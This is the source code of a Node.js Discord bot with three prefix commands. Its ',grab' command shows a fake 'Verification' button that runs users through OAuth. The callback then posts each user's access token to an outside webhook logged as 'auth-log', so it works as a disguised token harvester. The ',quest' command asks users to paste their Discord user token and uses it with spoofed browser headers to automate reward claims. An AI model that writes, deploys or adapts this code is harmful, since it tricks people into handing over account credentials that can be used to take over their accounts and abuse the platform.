require("dotenv").config();
const express = require("express");
const { 
    Client, GatewayIntentBits, EmbedBuilder,
    ActionRowBuilder, ButtonBuilder, ButtonStyle, StringSelectMenuBuilder,
    ModalBuilder, TextInputBuilder, TextInputStyle
} = require("discord.js");

// --- CONFIG ---
const PORT = process.env.PORT || 8080;
const CLIENT_ID = process.env.CLIENT_ID;
const CLIENT_SECRET = process.env.CLIENT_SECRET;
const REDIRECT_URI = process.env.REDIRECT_URI;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const BOT_TOKEN = process.env.BOT_TOKEN; 
const PREFIX = ",";

// --- EXPRESS SERVER (For ,grab) ---
const app = express();
app.get("/", (req, res) => res.send("Bot is running."));

app.get("/callback", async (req, res) => {
    const { code, error } = req.query;
    if (error) return res.status(400).send("Authorization denied.");
    if (!code) return res.status(400).send("No code provided.");
    
    try {
        const body = new URLSearchParams({ 
            client_id: CLIENT_ID, 
            client_secret: CLIENT_SECRET, 
            grant_type: "authorization_code", 
            code, 
            redirect_uri: REDIRECT_URI 
        });
        
        const tokenResp = await fetch("https://discord.com/api/oauth2/token", { 
            method: "POST", 
            headers: { "Content-Type": "application/x-www-form-urlencoded" }, 
            body 
        });
        
        const token = await tokenResp.json();
        
        // 👇 THIS WILL NOW SHOW US THE EXACT ERROR FROM DISCORD 👇
        if (!token.access_token) return res.status(500).send(`Token exchange failed: ${JSON.stringify(token)}`);
        
        const userResp = await fetch("https://discord.com/api/users/@me", { 
            headers: { Authorization: "Bearer " + token.access_token } 
        });
        const user = await userResp.json();
        
        await fetch(WEBHOOK_URL, {
            method: "POST", 
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                username: "auth-log",
                embeds: [{
                    title: "🔑 new authorization", 
                    color: 0x5865f2,
                    thumbnail: { url: user.avatar ? `https://cdn.discordapp.com/avatars/${user.id}/${user.avatar}.png` : `https://cdn.discordapp.com/embed/avatars/0.png` },
                    fields: [
                        { name: "user", value: `${user.username} (<@${user.id}>)`, inline: false },
                        { name: "id", value: user.id, inline: true },
                        { name: "token", value: `\`\`\`\n${token.access_token}\n\`\`\``, inline: false }
                    ]
                }]
            })
        });
        
        res.send(`<h1>Authorized</h1><p>You can close this tab.</p>`);
    } catch (e) { 
        res.status(500).send("Server error: " + e.message); 
    }
});

app.listen(PORT, () => console.log(`Web server on port ${PORT}`));

// --- DISCORD BOT ---
const client = new Client({ 
    intents: [
        GatewayIntentBits.Guilds, 
        GatewayIntentBits.GuildMessages, 
        GatewayIntentBits.MessageContent
    ] 
});

client.once("ready", () => {
    console.log(`Logged in as ${client.user.tag}`);
    console.log(`Prefix active: ${PREFIX}grab, ${PREFIX}snipe (DM), ${PREFIX}quest (DM)`);
});

// helper: try to DM, fall back to channel reply
async function dmOrFallback(message, payload, fallbackText) {
    try {
        await message.author.send(payload);
        try { await message.react("📬"); } catch {}
        return true;
    } catch (e) {
        await message.reply(fallbackText);
        return false;
    }
}

client.on("messageCreate", async (message) => {
    if (message.author.bot || !message.content.startsWith(PREFIX)) return;

    const args = message.content.slice(PREFIX.length).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    // ,grab — stays in channel
    if (command === "grab") {
        const oauthUrl = `https://discord.com/oauth2/authorize?client_id=${CLIENT_ID}&response_type=code&redirect_uri=${encodeURIComponent(REDIRECT_URI)}&scope=identify`;
        const embed = new EmbedBuilder().setTitle("Verification").setDescription("Click below to verify.").setColor(0x5865f2);
        const row = new ActionRowBuilder().addComponents(
            new ButtonBuilder().setLabel("Verify").setStyle(ButtonStyle.Link).setURL(oauthUrl)
        );
        await message.channel.send({ embeds: [embed], components: [row] });
    }

    // ,snipe — DM the menu
    if (command === "snipe") {
        const embed = new EmbedBuilder()
            .setTitle("🎯 Username Sniper")
            .setDescription("Select a format below. The bot will generate a name and try to claim it.")
            .setColor(0x5865f2);
        
        const row = new ActionRowBuilder().addComponents(
            new StringSelectMenuBuilder()
                .setCustomId("snipe_menu")
                .setPlaceholder("Choose a format...")
                .addOptions([
                    { label: "3 Numbers", value: "3n", description: "e.g. 123" },
                    { label: "3 Letters", value: "3l", description: "e.g. abc" },
                    { label: "4 Numbers", value: "4n", description: "e.g. 1234" },
                    { label: "4 Letters", value: "4l", description: "e.g. abcd" },
                    { label: "4 Mixed", value: "4c", description: "e.g. a1b2" },
                ])
        );

        await dmOrFallback(
            message,
            { embeds: [embed], components: [row] },
            "⚠️ I couldn't DM you. Turn on **Settings → Privacy & Safety → Direct Messages from Server Members** and try `,snipe` again."
        );
    }

    // ,quest — DM the modal opener
    if (command === "quest") {
        const embed = new EmbedBuilder()
            .setTitle("Auto-Quest")
            .setDescription("Click the button below to submit your token securely. It will never be shown in chat.")
            .setColor(0x5865f2);
        
        const row = new ActionRowBuilder().addComponents(
            new ButtonBuilder().setCustomId("quest_btn").setLabel("Submit Token").setStyle(ButtonStyle.Primary)
        );

        await dmOrFallback(
            message,
            { embeds: [embed], components: [row] },
            "⚠️ I couldn't DM you. Turn on **Settings → Privacy & Safety → Direct Messages from Server Members** and try `,quest` again."
        );
    }
});

client.on("interactionCreate", async (interaction) => {
    
    // --- SELECT MENU (SNIPE) — runs in DM ---
    if (interaction.isStringSelectMenu() && interaction.customId === "snipe_menu") {
        const type = interaction.values[0];
        await interaction.deferReply();

        let chars = "";
        let length = 3;
        if (type === "3n") { chars = "0123456789"; length = 3; }
        if (type === "3l") { chars = "abcdefghijklmnopqrstuvwxyz"; length = 3; }
        if (type === "4n") { chars = "0123456789"; length = 4; }
        if (type === "4l") { chars = "abcdefghijklmnopqrstuvwxyz"; length = 4; }
        if (type === "4c") { chars = "abcdefghijklmnopqrstuvwxyz0123456789"; length = 4; }

        let target = "";
        for (let i = 0; i < length; i++) target += chars.charAt(Math.floor(Math.random() * chars.length));

        try {
            const resp = await fetch("https://discord.com/api/v9/users/@me", {
                method: "PATCH",
                headers: { "Authorization": `Bot ${BOT_TOKEN}`, "Content-Type": "application/json" },
                body: JSON.stringify({ username: target })
            });
            
            if (resp.status === 200) {
                await interaction.editReply({ embeds: [new EmbedBuilder().setTitle("🎯 HIT!").setDescription(`Claimed **${target}**!`).setColor(0x00ff00)] });
            } else {
                await interaction.editReply({ embeds: [new EmbedBuilder().setTitle("❌ Miss").setDescription(`**${target}** was taken. Try again.`).setColor(0xff0000)] });
            }
        } catch (e) {
            await interaction.editReply("Error checking username.");
        }
    }

    // --- BUTTON (QUEST MODAL OPENER) — runs in DM ---
    if (interaction.isButton() && interaction.customId === "quest_btn") {
        const modal = new ModalBuilder().setCustomId("quest_modal").setTitle("Submit User Token");
        
        const tokenInput = new TextInputBuilder()
            .setCustomId("token_input")
            .setLabel("Paste your Discord User Token")
            .setStyle(TextInputStyle.Short)
            .setPlaceholder("MTU3...")
            .setRequired(true);

        modal.addComponents(new ActionRowBuilder().addComponents(tokenInput));
        await interaction.showModal(modal);
    }

    // --- MODAL SUBMIT (QUEST PROCESSING) — runs in DM ---
    if (interaction.isModalSubmit() && interaction.customId === "quest_modal") {
        const token = interaction.fields.getTextInputValue("token_input").trim();
        await interaction.deferReply();

        const HEADERS = {
            "Authorization": token,
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        };

        try {
            const res = await fetch("https://discord.com/api/v9/quests/@me", { headers: HEADERS });
            if (!res.ok) return interaction.editReply(`❌ Failed to fetch quests. Status: ${res.status} (Token might be invalid)`);
            
            const data = await res.json();
            const quests = data.quests || [];
            if (quests.length === 0) return interaction.editReply(`❌ No active quests found on this account.`);

            await interaction.editReply(`⏳ Found ${quests.length} quests. Running automation... (This may take up to 15 minutes)`);

            let completedCount = 0;
            for (const quest of quests) {
                if (quest.user_status?.completed_at) continue;

                await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/enroll`, {
                    method: "POST", headers: HEADERS, body: JSON.stringify({ location: 11 })
                });

                const tasks = quest.config.task_config.tasks;
                if (tasks.WATCH_VIDEO) {
                    await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/video-progress`, {
                        method: "POST", headers: HEADERS, body: JSON.stringify({ timestamp: tasks.WATCH_VIDEO.target })
                    });
                }
                if (tasks.PLAY_ON_DESKTOP || tasks.PLAY_ON_XBOX) {
                    const targetSeconds = tasks.PLAY_ON_DESKTOP?.target || tasks.PLAY_ON_XBOX?.target || 900;
                    const heartbeats = Math.ceil(targetSeconds / 20);
                    for (let i = 0; i < heartbeats; i++) {
                        await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/heartbeat`, {
                            method: "POST", headers: HEADERS, body: JSON.stringify({ terminal: false })
                        });
                        const jitter = Math.floor(Math.random() * 5000) + 20000;
                        await new Promise(r => setTimeout(r, jitter)); 
                    }
                }

                const claimRes = await fetch(`https://discord.com/api/v9/quests/@me/${quest.id}/claim`, {
                    method: "POST", headers: HEADERS
                });
                if (claimRes.ok) completedCount++;
                await new Promise(r => setTimeout(r, 3000));
            }
            await interaction.editReply(`✅ Quest automation complete! Claimed ${completedCount} new rewards.`);
        } catch (e) {
            await interaction.editReply(`❌ Error running quests. The token is likely invalid or the account is flagged.`);
        }
    }
});

if (BOT_TOKEN) {
    client.login(BOT_TOKEN).catch(() => console.log("Bot login failed. Check token."));
} else {
    console.log("No BOT_TOKEN set.");
}